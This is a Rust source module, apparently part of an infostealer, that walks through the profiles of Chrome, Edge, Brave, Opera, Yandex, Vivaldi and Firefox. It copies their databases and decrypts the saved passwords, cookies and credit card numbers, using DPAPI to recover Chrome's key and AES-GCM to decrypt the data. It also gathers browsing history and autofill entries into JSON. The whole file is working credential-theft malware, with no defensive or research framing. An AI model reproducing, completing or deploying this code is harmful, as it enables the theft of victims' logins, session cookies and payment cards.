// src/modules/browsers.rs
use crate::utils::b64;
use serde_json::{json, Value};
use std::fs;
use std::path::{Path, PathBuf};

// ---------- helpers ----------

fn appdata() -> PathBuf {
    dirs::data_dir().unwrap_or_else(|| PathBuf::from("."))
}

fn localappdata() -> PathBuf {
    dirs::data_local_dir().unwrap_or_else(|| PathBuf::from("."))
}

fn copy_db(src: &Path) -> Option<PathBuf> {
    if !src.exists() { return None; }
    let tmp = std::env::temp_dir().join(format!("wb_{}.db", crate::utils::now()));
    fs::copy(src, &tmp).ok()?;
    Some(tmp)
}

fn query_db(path: &Path, sql: &str) -> Vec<Vec<String>> {
    let mut out = Vec::new();
    let tmp = match copy_db(path) { Some(t) => t, None => return out };
    if let Ok(conn) = rusqlite::Connection::open(&tmp) {
        if let Ok(mut stmt) = conn.prepare(sql) {
            let cols = stmt.column_count();
            if let Ok(mut rows) = stmt.query([]) {
                while let Ok(Some(row)) = rows.next() {
                    let mut r = Vec::with_capacity(cols);
                    for i in 0..cols {
                        let v: String = row.get::<_, String>(i).unwrap_or_default();
                        r.push(v);
                    }
                    out.push(r);
                }
            }
        }
    }
    let _ = fs::remove_file(&tmp);
    out
}

fn query_db_bytes(path: &Path, sql: &str, blob_col: usize) -> Vec<(Vec<String>, Vec<u8>)> {
    let mut out = Vec::new();
    let tmp = match copy_db(path) { Some(t) => t, None => return out };
    if let Ok(conn) = rusqlite::Connection::open(&tmp) {
        if let Ok(mut stmt) = conn.prepare(sql) {
            let cols = stmt.column_count();
            if let Ok(mut rows) = stmt.query([]) {
                while let Ok(Some(row)) = rows.next() {
                    let mut r = Vec::with_capacity(cols);
                    let mut blob = Vec::new();
                    for i in 0..cols {
                        if i == blob_col {
                            blob = row.get::<_, Vec<u8>>(i).unwrap_or_default();
                            r.push(String::new());
                        } else {
                            let v: String = row.get::<_, String>(i).unwrap_or_default();
                            r.push(v);
                        }
                    }
                    out.push((r, blob));
                }
            }
        }
    }
    let _ = fs::remove_file(&tmp);
    out
}

// ---------- chrome decrypt (DPAPI + AES-GCM) ----------

fn dpapi_decrypt(data: &[u8]) -> Vec<u8> {
    #[cfg(windows)]
    {
        use winapi::um::dpapi::CryptUnprotectData;
        use winapi::um::wincrypt::DATA_BLOB;
        unsafe {
            let mut in_blob = DATA_BLOB {
                cbData: data.len() as u32,
                pbData: data.as_ptr() as *mut u8,
            };
            let mut out_blob = DATA_BLOB { cbData: 0, pbData: std::ptr::null_mut() };
            if CryptUnprotectData(&mut in_blob, std::ptr::null_mut(), std::ptr::null_mut(),
                                  std::ptr::null_mut(), std::ptr::null_mut(), 0, &mut out_blob) != 0 {
                let out = std::slice::from_raw_parts(out_blob.pbData, out_blob.cbData as usize).to_vec();
                winapi::um::winbase::LocalFree(out_blob.pbData as _);
                return out;
            }
        }
    }
    Vec::new()
}

fn chrome_key(local_state: &Path) -> Vec<u8> {
    if !local_state.exists() { return Vec::new(); }
    let data = match fs::read_to_string(local_state) { Ok(d) => d, Err(_) => return Vec::new() };
    let v: Value = match serde_json::from_str(&data) { Ok(v) => v, Err(_) => return Vec::new() };
    let enc = v.pointer("/os_crypt/encrypted_key").and_then(|x| x.as_str()).unwrap_or("");
    if enc.is_empty() { return Vec::new(); }
    let raw = match base64::Engine::decode(&base64::engine::general_purpose::STANDARD, enc) {
        Ok(r) => r, Err(_) => return Vec::new()
    };
    if raw.len() > 5 && &raw[..5] == b"DPAPI" {
        return dpapi_decrypt(&raw[5..]);
    }
    Vec::new()
}

fn decrypt_chrome(blob: &[u8], key: &[u8]) -> String {
    if blob.is_empty() { return String::new(); }
    if blob.len() > 3 && (&blob[..3] == b"v10" || &blob[..3] == b"v20") {
        if key.len() == 32 && blob.len() > 15 {
            use aes_gcm::aead::Aead;
            use aes_gcm::{Aes256Gcm, KeyInit, Nonce};
            let cipher = Aes256Gcm::new_from_slice(key).unwrap();
            let nonce = Nonce::from_slice(&blob[3..15]);
            if let Ok(pt) = cipher.decrypt(nonce, &blob[15..]) {
                return String::from_utf8_lossy(&pt).to_string();
            }
        }
        return String::new();
    }
    String::from_utf8_lossy(blob).to_string()
}

// ---------- chromium profile scan ----------

fn chromium_profiles(user_data: &Path) -> Vec<PathBuf> {
    let mut out = Vec::new();
    if let Ok(rd) = fs::read_dir(user_data) {
        for e in rd.flatten() {
            let p = e.path();
            if p.is_dir() && (p.join("Login Data").exists() || p.join("Cookies").exists()) {
                out.push(p);
            }
        }
    }
    out
}

fn collect_chromium(name: &str, user_data: &Path) -> Value {
    if !user_data.is_dir() {
        return json!({"browser": name, "profiles": []});
    }
    let local_state = user_data.join("Local State");
    let key = chrome_key(&local_state);
    let mut profiles = Vec::new();

    for prof in chromium_profiles(user_data) {
        let mut p = json!({
            "path": prof.to_string_lossy(),
            "logins": [],
            "cookies": [],
            "history": [],
            "autofill": [],
            "cards": [],
        });

        // logins
        let ld = prof.join("Login Data");
        if ld.exists() {
            let rows = query_db_bytes(&ld,
                "SELECT origin_url, username_value, password_value FROM logins", 2);
            let mut list = Vec::new();
            for (r, blob) in rows {
                list.push(json!({
                    "url": r.get(0).cloned().unwrap_or_default(),
                    "user": r.get(1).cloned().unwrap_or_default(),
                    "pass": decrypt_chrome(&blob, &key),
                }));
            }
            p["logins"] = json!(list);
        }

        // cookies
        let ck = if prof.join("Network").join("Cookies").exists() {
            prof.join("Network").join("Cookies")
        } else { prof.join("Cookies") };
        if ck.exists() {
            let rows = query_db_bytes(&ck,
                "SELECT host_key, name, value, encrypted_value FROM cookies", 3);
            let mut list = Vec::new();
            for (r, blob) in rows {
                let val = if !r.get(2).map(|s| s.is_empty()).unwrap_or(true) {
                    r.get(2).cloned().unwrap_or_default()
                } else {
                    decrypt_chrome(&blob, &key)
                };
                list.push(json!({
                    "host": r.get(0).cloned().unwrap_or_default(),
                    "name": r.get(1).cloned().unwrap_or_default(),
                    "value": val,
                }));
            }
            p["cookies"] = json!(list);
        }

        // history
        let hs = prof.join("History");
        if hs.exists() {
            let rows = query_db(&hs,
                "SELECT url, title, last_visit_time FROM urls ORDER BY last_visit_time DESC LIMIT 200");
            let list: Vec<_> = rows.iter().map(|r| json!({
                "url": r.get(0).cloned().unwrap_or_default(),
                "title": r.get(1).cloned().unwrap_or_default(),
            })).collect();
            p["history"] = json!(list);
        }

        // autofill + cards
        let wd = prof.join("Web Data");
        if wd.exists() {
            let af = query_db(&wd, "SELECT name, value FROM autofill");
            let list: Vec<_> = af.iter().map(|r| json!({
                "name": r.get(0).cloned().unwrap_or_default(),
                "value": r.get(1).cloned().unwrap_or_default(),
            })).collect();
            p["autofill"] = json!(list);

            let cards = query_db_bytes(&wd,
                "SELECT card_number_encrypted, expiration_month, name_on_card FROM credit_cards", 0);
            let clist: Vec<_> = cards.iter().map(|(r, blob)| json!({
                "number": decrypt_chrome(blob, &key),
                "exp": r.get(1).cloned().unwrap_or_default(),
                "name": r.get(2).cloned().unwrap_or_default(),
            })).collect();
            p["cards"] = json!(clist);
        }

        profiles.push(p);
    }

    json!({"browser": name, "profiles": profiles})
}

// ---------- firefox ----------

fn firefox_profiles() -> Vec<PathBuf> {
    let base = appdata().join("Mozilla").join("Firefox").join("Profiles");
    let mut out = Vec::new();
    if let Ok(rd) = fs::read_dir(&base) {
        for e in rd.flatten() {
            if e.path().is_dir() { out.push(e.path()); }
        }
    }
    out
}

fn collect_firefox() -> Value {
    let mut profiles = Vec::new();
    for prof in firefox_profiles() {
        let mut p = json!({
            "path": prof.to_string_lossy(),
            "logins": [],
            "cookies": [],
            "history": [],
            "autofill": [],
        });

        let ld = prof.join("logins.json");
        if ld.exists() {
            if let Ok(data) = fs::read_to_string(&ld) {
                if let Ok(v) = serde_json::from_str::<Value>(&data) {
                    if let Some(logins) = v.get("logins").and_then(|x| x.as_array()) {
                        let list: Vec<_> = logins.iter().map(|l| json!({
                            "host": l.get("hostname").and_then(|x| x.as_str()).unwrap_or(""),
                            "user_enc": l.get("encryptedUsername").and_then(|x| x.as_str()).unwrap_or(""),
                            "pass_enc": l.get("encryptedPassword").and_then(|x| x.as_str()).unwrap_or(""),
                        })).collect();
                        p["logins"] = json!(list);
                    }
                }
            }
        }

        let ck = prof.join("cookies.sqlite");
        if ck.exists() {
            let rows = query_db(&ck, "SELECT host, name, value FROM moz_cookies");
            let list: Vec<_> = rows.iter().map(|r| json!({
                "host": r.get(0).cloned().unwrap_or_default(),
                "name": r.get(1).cloned().unwrap_or_default(),
                "value": r.get(2).cloned().unwrap_or_default(),
            })).collect();
            p["cookies"] = json!(list);
        }

        let hs = prof.join("places.sqlite");
        if hs.exists() {
            let rows = query_db(&hs,
                "SELECT url, title FROM moz_places ORDER BY last_visit_date DESC LIMIT 200");
            let list: Vec<_> = rows.iter().map(|r| json!({
                "url": r.get(0).cloned().unwrap_or_default(),
                "title": r.get(1).cloned().unwrap_or_default(),
            })).collect();
            p["history"] = json!(list);
        }

        let fh = prof.join("formhistory.sqlite");
        if fh.exists() {
            let rows = query_db(&fh, "SELECT fieldname, value FROM moz_formhistory");
            let list: Vec<_> = rows.iter().map(|r| json!({
                "name": r.get(0).cloned().unwrap_or_default(),
                "value": r.get(1).cloned().unwrap_or_default(),
            })).collect();
            p["autofill"] = json!(list);
        }

        profiles.push(p);
    }
    json!({"browser": "firefox", "profiles": profiles})
}

// ---------- public ----------

pub fn chrome() -> Value {
    collect_chromium("chrome", &localappdata().join("Google").join("Chrome").join("User Data"))
}
pub fn edge() -> Value {
    collect_chromium("edge", &localappdata().join("Microsoft").join("Edge").join("User Data"))
}
pub fn brave() -> Value {
    collect_chromium("brave", &localappdata().join("BraveSoftware").join("Brave-Browser").join("User Data"))
}
pub fn opera() -> Value {
    collect_chromium("opera", &appdata().join("Opera Software").join("Opera Stable"))
}
pub fn yandex() -> Value {
    collect_chromium("yandex", &localappdata().join("Yandex").join("YandexBrowser").join("User Data"))
}
pub fn vivaldi() -> Value {
    collect_chromium("vivaldi", &localappdata().join("Vivaldi").join("User Data"))
}
pub fn firefox() -> Value {
    collect_firefox()
}
pub fn all() -> Value {
    json!({
        "chrome": chrome(),
        "edge": edge(),
        "brave": brave(),
        "opera": opera(),
        "yandex": yandex(),
        "vivaldi": vivaldi(),
        "firefox": firefox(),
    })
}
